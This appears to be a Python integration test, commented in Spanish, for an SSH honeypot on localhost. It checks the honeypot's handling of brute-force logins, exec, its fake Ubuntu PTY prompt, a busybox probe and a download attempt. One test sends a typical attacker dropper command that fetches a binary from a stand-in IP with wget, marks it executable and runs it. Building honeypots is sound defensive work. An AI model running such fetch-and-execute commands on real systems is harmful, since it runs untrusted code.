"""Prueba de integración contra el honeypot corriendo (localhost:2222).

Uso:  python -m tests.test_ssh
Verifica: banner, fuerza bruta (rechazo y aceptación tras N intentos), exec, PTY, busybox, wget.
"""
import asyncio
import os
import re
import sys

import asyncssh

HOST = "127.0.0.1"
PORT = int(os.environ.get("TEST_SSH_PORT", "2222"))


class Pw(asyncssh.SSHClient):
    def __init__(self, pws: list[str]) -> None:
        self.it = iter(pws)

    def password_auth_requested(self) -> str | None:
        return next(self.it, None)


async def connect(user: str, pws: list[str]) -> asyncssh.SSHClientConnection:
    return await asyncssh.connect(HOST, PORT, username=user, known_hosts=None,
                                  client_factory=lambda: Pw(pws), preferred_auth="password")


async def main() -> None:
    ok = True

    def check(name: str, cond: bool, extra: str = "") -> None:
        nonlocal ok
        ok &= cond
        print(f"{'OK ' if cond else 'FAIL'} {name} {extra}")

    # 1) contraseñas fuertes: 2 intentos y se rinde -> rechazado
    try:
        c = await connect("root", ["Zx!92kq", "Qq77!aa"])
        c.close()
        check("rechaza contraseñas fuertes (<ACCEPT_AFTER)", False)
    except asyncssh.PermissionDenied:
        check("rechaza contraseñas fuertes (<ACCEPT_AFTER)", True)

    # 2) acepta tras 3 intentos
    async with await connect("admin", ["a1!", "b2@", "c3#"]) as c:
        check("acepta al 3er intento", True, c.get_extra_info("server_version"))
        r = await c.run("whoami; pwd", check=False)
        check("exec con usuario no root", r.stdout == "admin\n/home/admin\n", repr(r.stdout))

    # 3) contraseña débil + exec + busybox + wget
    async with await connect("root", ["123456"]) as c:
        r = await c.run("/bin/busybox ECCHI", check=False)
        check("busybox applet not found", "ECCHI: applet not found" in (r.stderr or "") + (r.stdout or ""))
        r = await c.run("cd /tmp && wget -q http://203.0.113.9/x -O x && chmod +x x && ./x", check=False)
        out = (r.stdout or "") + (r.stderr or "")
        check("binario descargado -> Exec format error", "Exec format error" in out, repr(out))

    # 3b) coherencia: root ya "tiene" la contraseña 123456 → otra contraseña débil ya NO funciona
    try:
        c = await connect("root", ["root"])
        c.close()
        check("root:root rechazada (root ya usa 123456)", False)
    except asyncssh.PermissionDenied:
        check("root:root rechazada (root ya usa 123456)", True)

    # 4) PTY interactiva
    async with await connect("root", ["123456"]) as c:
        p = await c.create_process(term_type="xterm", term_size=(100, 30))
        p.stdin.write("uname -a\n")
        p.stdin.write("exit\n")
        out = await asyncio.wait_for(p.stdout.read(), 10)
        check("PTY: MOTD de Ubuntu", "Welcome to Ubuntu 22.04" in out)
        plain = re.sub(r"\x1b\[[0-9;]*m", "", out)        # el prompt real de Ubuntu lleva colores
        check("PTY: prompt root", "root@srv-prod-01:~# " in plain)
        check("PTY: salida con \\r\\n", "GNU/Linux\r\n" in out, repr(out[-160:]))

    print("\nTODO OK" if ok else "\nHUBO FALLOS")
    sys.exit(0 if ok else 1)


if __name__ == "__main__":
    asyncio.run(main())
